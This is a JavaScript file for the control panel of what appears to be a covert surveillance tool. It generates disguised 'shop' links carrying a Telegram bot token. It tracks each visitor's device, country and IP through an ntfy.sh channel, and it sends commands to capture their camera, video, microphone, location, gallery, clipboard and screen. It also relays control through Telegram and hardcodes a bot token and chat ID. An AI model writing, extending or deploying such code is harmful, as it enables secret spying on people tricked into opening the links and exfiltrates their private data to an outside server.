const HUB='https://ntfy.sh/venice_lamsa_7f3c91ab2e5d';
const TOKEN='9109612705:AAFKY7WiAOTzdSAFBWYwS0dRQQljbmx7vNk';
const CHATID='770824207';
const SHOP=new URL('../shop/',location.href).href;
const $=i=>document.getElementById(i);
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
const FEATS=[['info','معلومات'],['cmd','أوامر'],['auto','جلب مستمر'],['clipboard','حافظة'],['camFront','صورة أمامية'],['camBack','صورة خلفية'],['videoFront','فيديو أمامي'],['videoBack','فيديو خلفي'],['audio','صوت'],['loc','موقع'],['watch','تتبع'],['gallery','استوديو'],['screen','شاشة'],['devices','أجهزة'],['burstFront','سلسلة']];
const DEFON=['info','cmd','auto'];
function log(h){$('log').innerHTML='<div>'+h+'</div>'+$('log').innerHTML;}
function toast2(m){$('st').textContent=m;setTimeout(()=>$('st').textContent='',3000);}
const stb=document.createElement('div');
stb.style.cssText='font-size:11px;margin-bottom:10px;font-weight:700';
stb.textContent='● جارٍ فحص القناة...';
document.body.insertBefore(stb,document.body.firstChild);
function hubOK(ok){stb.innerHTML=ok?'<span style="color:#3ddc84">● القناة متصلة</span>':'<span style="color:#ff8a8a">● القناة متعطلة — أعد تحميل الصفحة أو جرّب شبكة أخرى</span>';}
$('k').value=TOKEN;$('c').value=CHATID;$('b').value=SHOP;
$('ch').innerHTML=FEATS.map(f=>'<span class="chip '+(DEFON.includes(f[0])?'on':'')+'" data-v="'+f[0]+'">'+f[1]+'</span>').join('');
$('ch').onclick=e=>{const c=e.target.closest('.chip');if(c)c.classList.toggle('on');};
const enc=o=>btoa(JSON.stringify(o)).replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');
function base(){let v=$('b').value.trim()||SHOP;if(!/^https?:\/\//i.test(v))v='https://'+v;return v.replace(/[?#].*/,'').replace(/\/?$/,'/');}
function creds(){const k=$('k').value.trim(),c=$('c').value.trim();
if(!/^\d{5,}:[A-Za-z0-9_-]{20,}$/.test(k)){toast2('توكن غير صالح');return null;}
if(!/^-?\d{5,}$/.test(c)){toast2('Chat ID غير صالح');return null;}return {k:k,c:c};}
function setLink(u){$('lnk').textContent=u;}
$('gen').onclick=()=>{
const cr=creds();if(!cr)return;
const f=[...document.querySelectorAll('.chip.on')].map(x=>x.dataset.v).join(',');
if(!f)return toast2('اختر ميزة');
setLink(base()+'?o='+encodeURIComponent(enc({c:cr.c,k:cr.k,f:f,n:$('n').value,i:$('i').value})));
toast2('تم إنشاء الرابط');};
$('clr').onclick=()=>{setLink(base());toast2('رابط نظيف');};
$('cp').onclick=async()=>{const t=$('lnk').textContent;if(!t||t==='—')return toast2('أنشئ رابطًا أولًا');try{await navigator.clipboard.writeText(t);toast2('تم النسخ');}catch(e){toast2('انسخ يدويًا');}};
$('op').onclick=()=>{const u=$('lnk').textContent;if(u&&u!=='—')window.open(u,'_blank');};
$('gid').onclick=async()=>{
const k=$('k').value.trim();if(!k)return toast2('ضع التوكن');
try{const r=await fetch('https://api.telegram.org/bot'+k+'/getUpdates?limit=20');const j=await r.json();
const m=(j.result||[]).map(u=>u.message).filter(Boolean).pop();
if(!m)return toast2('أرسل /start للبوت أولًا');
$('c').value=m.chat.id;toast2('تم الجلب');}catch(e){toast2('فشل الاتصال');}};
const users=new Map();let sel=null,since='all',pollFails=0;
async function pub(o){
const body=JSON.stringify(o);
for(let i=0;i<3;i++){
try{const r=await fetch(HUB,{method:'POST',body:body,mode:'cors',cache:'no-store'});
if(r.ok){hubOK(true);return true;}}catch(e){}
await sleep(400*(i+1));
}
hubOK(false);return false;
}
async function poll(){
try{
const r=await fetch(HUB+'/json?poll=1&since='+encodeURIComponent(since),{cache:'no-store'});
if(r.ok){pollFails=0;hubOK(true);const txt=await r.text();
for(const line of txt.split('\n')){if(!line.trim())continue;let m;try{m=JSON.parse(line);}catch(e){continue;}
since=m.id;let d;try{d=JSON.parse(m.message);}catch(e){continue;}
if(d.t==='hi'||d.t==='hb'){
const u=users.get(d.sid)||{sid:d.sid};Object.assign(u,d,{ts:Date.now()});users.set(d.sid,u);
if(d.t==='hi')log('<b>زيارة</b> '+d.sid+' — '+(d.ctry||'')+' '+(d.dev||''));
render();}
else if(d.t==='msg')log('<b>رسالة</b> '+d.sid+': '+d.text);}}
else{pollFails++;hubOK(false);}
}catch(e){pollFails++;hubOK(false);}
setTimeout(poll,pollFails>2?6000:2500);
}
poll();
function render(){
const list=[...users.values()].sort((a,b)=>b.ts-a.ts).slice(0,60);
$('cnt').textContent=list.length;
if(!list.length)return;
$('users').innerHTML=list.map(u=>{
const on=Date.now()-u.ts<70000;
return '<div class="u '+(sel===u.sid?'sel':'')+'" data-s="'+u.sid+'">'+
'<div class="uh"><span class="d '+(on?'on':'')+'"></span><b>'+u.sid+'</b>'+(u.a?' <span style="font-size:10px;color:#3ddc84">● جلب</span>':'')+
'<span class="sp"></span><small>'+(on?'نشط':'خامل')+' · '+new Date(u.ts).toLocaleTimeString('ar-EG')+'</small></div>'+
'<div class="um">'+(u.dev||'?')+' · '+(u.ctry||'?')+' · '+(u.ip||'?')+(u.back?' · عائد':'')+'</div>'+
'<div class="acts">'+
'<button data-a="p">📸</button><button data-a="pb">🖼️</button><button data-a="v">🎥</button><button data-a="vb">🔙</button>'+
'<button data-a="a">🎤</button><button data-a="loc">📍</button><button data-a="watch">📡</button><button data-a="gal">🗂️</button>'+
'<button data-a="dev">🎛️</button><button data-a="clip">📋</button><button data-a="screen">🖥️</button><button data-a="info">ℹ️</button>'+
'<button data-a="auto">▶️ جلب</button><button data-a="start">🔄 استئناف</button><button data-a="stop">⏸️ إيقاف</button><button data-a="kill">⛔ كامل</button>'+
'</div></div>';}).join('');
}
setInterval(render,3000);
$('users').onclick=e=>{
const u=e.target.closest('.u');const b=e.target.closest('button');
if(b&&u){cmd(u.dataset.s,b.dataset.a);return;}
if(u){sel=u.dataset.s;render();log('تحديد '+sel);}};
async function cmd(sid,c){if(!sid)return toast2('اختر مستخدمًا');const ok=await pub({t:'cmd',sid:sid,c:c});log((ok?'<b>→</b> ':'<i>×</i> ')+sid+' : '+c);}
$('sayBtn').onclick=async()=>{
const t=$('say').value.trim();if(!t)return;
if(!sel)return toast2('اختر مستخدمًا');
await pub({t:'say',sid:sel,text:t});$('say').value='';log('<b>→</b> رسالة لـ '+sel);};
$('stopAll').onclick=()=>{users.forEach(u=>pub({t:'cmd',sid:u.sid,c:'stop'}));log('<i>إيقاف الكل</i>');};
$('killSel').onclick=()=>{if(!sel)return toast2('اختر مستخدمًا');cmd(sel,'kill');};
$('tgl').onclick=async()=>{
const cr=creds();if(!cr)return;
const list=[...users.values()].sort((a,b)=>b.ts-a.ts).slice(0,25);
if(!list.length)return toast2('لا يوجد مستخدمون');
const txt='👥 المستخدمون النشطون\n\n'+list.map(u=>'🆔 '+u.sid+'\n'+u.dev+' · '+u.ctry+' · '+u.ip+'\n/p '+u.sid).join('\n\n');
const f=new FormData();f.append('chat_id',cr.c);f.append('text',txt);
await fetch('https://api.telegram.org/bot'+cr.k+'/sendMessage',{method:'POST',body:f});
toast2('أُرسلت القائمة');};
let off=0,brg=false;
async function bridge(){
if(!brg)return;
const k=$('k').value.trim(),c=$('c').value.trim();
if(k&&c){
try{
const r=await fetch('https://api.telegram.org/bot'+k+'/getUpdates?timeout=0&limit=10&offset='+off);
const j=await r.json();
if(j.ok)for(const u of j.result){
off=u.update_id+1;
const txt=((u.message&&u.message.text)||'').trim();
if(!txt.startsWith('/'))continue;
const parts=txt.split(/\s+/);const c2=parts[0].slice(1).toLowerCase();const sid=parts[1]||sel;
if(c2==='say'){await pub({t:'say',sid:sid,text:parts.slice(2).join(' ')});log('<b>→</b> say '+sid);}
else if(c2==='users'){$('tgl').click();}
else if(sid){await cmd(sid,c2);}
}}catch(e){}
}
setTimeout(bridge,3000);
}
$('brg').onclick=()=>{
brg=!brg;
$('brg').textContent=brg?'إيقاف الجسر':'تشغيل جسر تلجرام';
$('brg').className='btn '+(brg?'r':'g');
log(brg?'<b>الجسر يعمل</b>':'<i>الجسر متوقف</i>');
if(brg)bridge();};
